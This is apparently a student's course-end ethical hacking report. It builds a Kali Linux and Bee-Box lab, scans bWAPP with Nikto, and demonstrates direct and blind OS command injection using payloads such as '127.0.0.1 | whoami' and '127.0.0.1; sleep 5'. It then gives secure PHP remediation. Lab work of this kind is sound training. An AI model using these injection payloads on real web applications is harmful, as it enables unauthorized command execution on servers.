# Ethical Hacking and VAPT

## Course-End Project

**Project:** Installing and Using OpenVAS for Vulnerability Scanning on Windows and Linux Systems  
**Detailed scope:** OS Command Injection in Linux-based web applications  
**Tools:** Kali Linux, Bee-Box, bWAPP, Nikto, VirtualBox/VMware  
**Prepared for:** Course-end project submission

---

## 1. Executive Summary

This project recreates a controlled corporate-style lab in which a Kali Linux
attacker machine and a Bee-Box target machine are placed on the same private
network. The target hosts bWAPP, a deliberately vulnerable web application.
The assessment demonstrates:

1. Lab deployment and network connectivity.
2. Access to bWAPP and selection of the OS Command Injection modules.
3. Surface-level web scanning with Nikto.
4. Direct OS command injection using shell metacharacters.
5. Blind OS command injection using delays and filesystem artifacts.
6. Risk analysis and secure coding remediation.

The project follows the detailed Tasks section in the supplied problem
statement. The PDF title mentions OpenVAS, but the objectives and all four
tasks specifically require Kali Linux, Bee-Box, bWAPP, and Nikto. Therefore,
this report uses Nikto for the required web scan and explains OpenVAS as an
optional broader vulnerability-management extension.

> **Authorization notice:** Run these procedures only in an isolated lab that
> you own or have explicit permission to test. Do not use these payloads
> against systems without written authorization.

---

## 2. Project Objectives

- Demonstrate identification of OS command injection weaknesses.
- Demonstrate direct command execution and blind command execution.
- Use Nikto to identify outdated software, exposed files, and insecure HTTP
  configuration.
- Explain impact, evidence, and remediation.
- Apply secure input validation and command construction practices.

---

## 3. Lab Architecture

```text
+----------------------+       Host-Only Network       +----------------------+
| Kali Linux           |<---------------------------->| Bee-Box              |
| Attacker             |      192.168.56.0/24         | Target               |
| 192.168.56.102       |                              | 192.168.56.101       |
+----------------------+                              +----------------------+
                                                              |
                                                              | Apache + bWAPP
                                                              | 192.168.56.101/bWAPP/
                                                              +----------------------+
```

Recommended VM network settings:

- Both VMs: **Host-only Adapter** or an isolated internal network.
- Disable NAT or bridged access for the target VM.
- Use a non-routable private subnet such as `192.168.56.0/24`.
- Assign static addresses for repeatable evidence.

---

## 4. Prerequisites

### Kali Linux

- Kali Linux VM with network access.
- `nikto`, `curl`, and `nmap` installed.
- User with `sudo` privileges.

Install missing tools:

```bash
sudo apt update
sudo apt install -y nikto curl nmap
```

### Bee-Box

- Bee-Box VM with Apache and bWAPP.
- The target VM is reachable from Kali.
- Apache is running.

### Suggested IP addresses

```text
Kali:    192.168.56.102
Bee-Box: 192.168.56.101
```

Replace these addresses with the addresses assigned by your VM manager.

---

## 5. Task 1 - Set Up the Lab Environment

### 5.1 Configure the VM network

1. In VirtualBox or VMware, create an isolated host-only network.
2. Attach Kali Linux and Bee-Box to the same host-only adapter.
3. Disable the target VM's Internet-facing network adapter.
4. Start both VMs.

### 5.2 Configure Kali Linux

```bash
ip address
sudo ip address add 192.168.56.102/24 dev eth0
sudo ip link set eth0 up
ip route
```

If the VM manager provides DHCP, use:

```bash
sudo dhclient -v
```

### 5.3 Configure Bee-Box

Bee-Box may use a legacy network interface name. Confirm the interface and
address:

```bash
ifconfig
sudo ifconfig eth0 192.168.56.101 netmask 255.255.255.0 up
```

On newer Bee-Box images:

```bash
ip address
sudo ip address add 192.168.56.101/24 dev eth0
```

### 5.4 Verify connectivity

On Kali:

```bash
ping -c 4 192.168.56.101
sudo nmap -sV -p 80 192.168.56.101
curl -I http://192.168.56.101/
```

Expected evidence:

- Four successful ICMP replies.
- Port 80 is open.
- HTTP response headers are returned.
- No Internet routing is required.

### 5.5 Start Apache and bWAPP

On Bee-Box:

```bash
sudo service apache2 start
sudo service apache2 status
sudo netstat -tulpn | grep :80
```

The bWAPP URL should be:

```text
http://192.168.56.101/bWAPP/
```

---

## 6. Task 2 - Access bWAPP and Select the Module

1. Open the bWAPP URL in Kali's browser.
2. Log in with the bWAPP default credentials:

```text
Username: bee
Password: bug
```

3. Select **low** security for controlled exploitation.
4. Open the **OS Command Injection** module.
5. Open the **OS Command Injection - Blind** module separately.

The login page and blind module are shown in the supplied problem statement:

![bWAPP login page reference](evidence/bwapp-login-reference.jpg)

![OS Command Injection - Blind reference](evidence/os-command-injection-blind-reference.jpg)

### 6.1 Direct module behavior

The direct module accepts an IP address and returns command output. It is
normally used to ping a host. At low security, the application passes the
user-supplied value to a shell command without adequate validation.

### 6.2 Blind module behavior

The blind module does not return command output. Verification therefore uses:

- A delay (`sleep`) to confirm command execution.
- A filesystem artifact (`touch`) to confirm execution.
- A second request or server-side check to verify the artifact.

---

## 7. Task 3 - Scan with Nikto

Run Nikto from Kali against the Bee-Box web server:

```bash
nikto -h http://192.168.56.101 -o nikto-beebox.txt -Format txt
```

For a more focused HTTP scan:

```bash
nikto -h http://192.168.56.101/bWAPP/ \
  -o nikto-bwapp.txt -Format txt
```

Optional structured output:

```bash
nikto -h http://192.168.56.101/bWAPP/ \
  -o nikto-bwapp.csv -Format csv
```

Review:

- Server banner and software version.
- Missing security headers.
- Directory indexing.
- Exposed administrative or backup files.
- Outdated components.
- `robots.txt`, test pages, and debug endpoints.

Save the output:

```bash
mkdir -p evidence
nikto -h http://192.168.56.101/bWAPP/ \
  -o evidence/nikto-bwapp.txt -Format txt
```

Nikto is a surface-level scanner. A clean Nikto result does not prove that
the application is secure. The command-injection test is a separate
application-layer validation.

---

## 8. Task 4 - Direct OS Command Injection

In the **OS Command Injection** module, enter a valid-looking target followed
by a shell metacharacter and command.

### 8.1 Pipe payload

```text
127.0.0.1 | whoami
```

Expected result:

- The ping result is shown.
- The current OS account is also shown.
- The account is commonly `www-data` in a Linux Apache/PHP deployment.

### 8.2 AND payload

```text
127.0.0.1 && id
```

Expected result:

- `id` output includes the web-server account and groups.

### 8.3 Semicolon payload

```text
127.0.0.1; ls -la
```

Expected result:

- Directory listing output appears after the ping operation.

### 8.4 Direct execution evidence

Capture:

- The browser request with the payload visible.
- The response showing `whoami`, `id`, or `ls`.
- The bWAPP security level set to low.
- The target IP and module name.

Do not include passwords or unrelated system data in the submission.

---

## 9. Blind OS Command Injection

Use the **OS Command Injection - Blind** module.

### 9.1 Timing confirmation

Payload:

```text
127.0.0.1; sleep 5
```

Expected result:

- The response arrives approximately five seconds later.
- The delay is consistent across repeated tests.

To reduce false positives, compare against a normal request:

```text
127.0.0.1
```

If normal response time is near 1 second and the payload takes near 6 seconds,
the delay supports command execution.

### 9.2 Filesystem artifact

Payload:

```text
127.0.0.1; touch /tmp/bwapp_cmd_injection_test
```

On Bee-Box, verify:

```bash
ls -l /tmp/bwapp_cmd_injection_test
stat /tmp/bwapp_cmd_injection_test
```

Expected result:

- The file exists.
- Its timestamp is close to the test time.

### 9.3 Content artifact

Payload:

```text
127.0.0.1; echo bwapp-command-injection > /tmp/bwapp_cmd_injection_result
```

On Bee-Box:

```bash
cat /tmp/bwapp_cmd_injection_result
```

Expected result:

```text
bwapp-command-injection
```

### 9.4 Clean up

On Bee-Box:

```bash
sudo rm -f /tmp/bwapp_cmd_injection_test
sudo rm -f /tmp/bwapp_cmd_injection_result
```

---

## 10. Evidence Checklist

Capture the following evidence in a local `evidence/` folder:

1. `01-kali-beebox-network.png` - IP addresses and connectivity.
2. `02-bwapp-login.png` - Login page and low security level.
3. `03-direct-module.png` - Direct module and payload.
4. `04-direct-whoami.png` - `whoami` response.
5. `05-direct-id.png` - `id` response.
6. `06-direct-ls.png` - `ls` response.
7. `07-blind-module.png` - Blind module and payload.
8. `08-blind-delay.png` - Timing comparison.
9. `09-blind-artifact.png` - File exists on Bee-Box.
10. `10-nikto-output.png` - Nikto findings.
11. `11-nikto-output.txt` - Full Nikto text output.
12. `12-mitigation-validation.png` - Blocked payload response.

For each screenshot, include:

- Date and time.
- Target IP.
- Module name.
- Test payload.
- Result.

---

## 11. Findings and Risk Analysis

### Finding 1 - OS command injection

**Severity:** Critical  
**Affected module:** OS Command Injection and OS Command Injection - Blind  
**Security level:** Low

The application passes attacker-controlled input to a shell command. Shell
metacharacters such as `|`, `&&`, and `;` allow commands to be appended to
the intended ping operation.

**Impact**

- Unauthorized command execution as the web-server account.
- Disclosure of system account and group information.
- Read access to application files and configuration.
- Creation or modification of files.
- Potential lateral movement or full server compromise.

### Finding 2 - Surface-level server exposure

Nikto may identify an outdated server banner, insecure headers, exposed files,
or directory listings. These findings increase attack surface but are not by
themselves proof of command injection.

### Finding 3 - Blind vulnerability

The blind module does not print command output. Nevertheless, timing and
filesystem artifacts demonstrate execution. This makes blind command
injection difficult to detect from a browser response alone.

---

## 12. Mitigation - Secure Coding

The primary fix is to avoid a shell and pass each command argument separately.
The following PHP example uses `proc_open()` with an argument array:

```php
<?php
$target = $_POST['target'] ?? '';

if (!filter_var($target, FILTER_VALIDATE_IP)) {
    http_response_code(400);
    exit('Invalid IP address.');
}

$command = ['ping', '-c', '1', '-W', '2', $target];
$descriptors = [
    0 => ['pipe', 'r'],
    1 => ['pipe', 'w'],
    2 => ['pipe', 'w'],
];

$process = proc_open($command, $descriptors, $pipes);

if (!is_resource($process)) {
    http_response_code(500);
    exit('Unable to execute ping.');
}

fclose($pipes[0]);
$output = stream_get_contents($pipes[1]);
$errors = stream_get_contents($pipes[2]);
fclose($pipes[1]);
fclose($pipes[2]);
$status = proc_close($process);

if ($status !== 0) {
    http_response_code(500);
    exit('Ping failed.');
}

echo htmlspecialchars($output, ENT_QUOTES, 'UTF-8');
```

For PHP versions that do not support argument arrays, use a strict allowlist
and `escapeshellarg()`:

```php
$target = $_POST['target'] ?? '';

if (!filter_var($target, FILTER_VALIDATE_IP)) {
    exit('Invalid IP address.');
}

$safeTarget = escapeshellarg($target);
$command = "ping -c 1 -W 2 " . $safeTarget;
exec($command, $output, $status);
```

This compatible fallback is safer than concatenating raw input, but a
separate-argument API is preferred where available.

The secure example is included as:

```text
lab/secure_ping.php
```

---

## 13. Additional Hardening

- Run Apache/PHP with the least-privileged account.
- Remove write access to application directories for the web account.
- Disable unused PHP functions where operationally possible.
- Keep Apache, PHP, and Linux packages patched.
- Remove exposed test pages, backup files, and debug endpoints.
- Add security headers and disable verbose server banners.
- Use a Web Application Firewall as defense in depth, not as a replacement
  for secure coding.
- Log command execution attempts and alert on shell metacharacters.
- Restrict outbound network access from the web tier.
- Use a system-level security control such as AppArmor or SELinux.

---

## 14. Validation of the Mitigation

After applying the secure code:

1. Submit a valid IP address such as `127.0.0.1`.
2. Verify that the ping operation succeeds.
3. Submit each malicious payload:

```text
127.0.0.1 | whoami
127.0.0.1 && id
127.0.0.1; ls
127.0.0.1; sleep 5
```

Expected result:

- The application returns HTTP 400 for invalid input.
- No command output appears.
- No delay occurs.
- No artifact file is created.
- The application log records the rejected input.

---

## 15. Optional OpenVAS Extension

The supplied title mentions OpenVAS. OpenVAS can be added as an optional
broader vulnerability-management scan:

```bash
sudo apt update
sudo apt install -y gvm
sudo gvm-setup
sudo gvm-start
```

OpenVAS is not a substitute for the required Nikto and bWAPP tests. It may
provide host and service-level findings, while Nikto verifies the web server
and bWAPP verifies application-layer command injection.

---

## 16. Conclusion

The project demonstrates the complete workflow required by the problem
statement:

- Kali Linux and Bee-Box are placed on an isolated private network.
- bWAPP is accessed and the OS Command Injection modules are selected.
- Nikto scans the target for surface-level web weaknesses.
- Direct injection demonstrates command output through `whoami`, `id`, and
  `ls`.
- Blind injection demonstrates execution through timing and filesystem
  artifacts.
- Secure coding removes shell interpretation and validates IP input.

The critical finding is that shell metacharacters are interpreted by the
server. The appropriate mitigation is strict input validation plus
separate-argument command execution, with least-privilege and patching as
additional defense-in-depth controls.

---

## 17. References

- OWASP: OS Command Injection
- OWASP: Command Injection Prevention Cheat Sheet
- Nikto project documentation
- Kali Linux documentation
- bWAPP project documentation
- Bee-Box / Metasploitable test environment documentation
- PHP `filter_var`, `proc_open`, and `escapeshellarg` documentation

---

## Appendix A - Exact Command List

```bash
# Kali network
ip address
sudo ip address add 192.168.56.102/24 dev eth0
sudo ip link set eth0 up

# Connectivity
ping -c 4 192.168.56.101
sudo nmap -sV -p 80 192.168.56.101
curl -I http://192.168.56.101/

# Nikto
mkdir -p evidence
nikto -h http://192.168.56.101/bWAPP/ \
  -o evidence/nikto-bwapp.txt -Format txt

# Direct payloads
127.0.0.1 | whoami
127.0.0.1 && id
127.0.0.1; ls -la

# Blind payloads
127.0.0.1; sleep 5
127.0.0.1; touch /tmp/bwapp_cmd_injection_test
127.0.0.1; echo bwapp-command-injection \
  > /tmp/bwapp_cmd_injection_result

# Bee-Box verification
ls -l /tmp/bwapp_cmd_injection_test
cat /tmp/bwapp_cmd_injection_result

# Cleanup
sudo rm -f /tmp/bwapp_cmd_injection_test
sudo rm -f /tmp/bwapp_cmd_injection_result
```

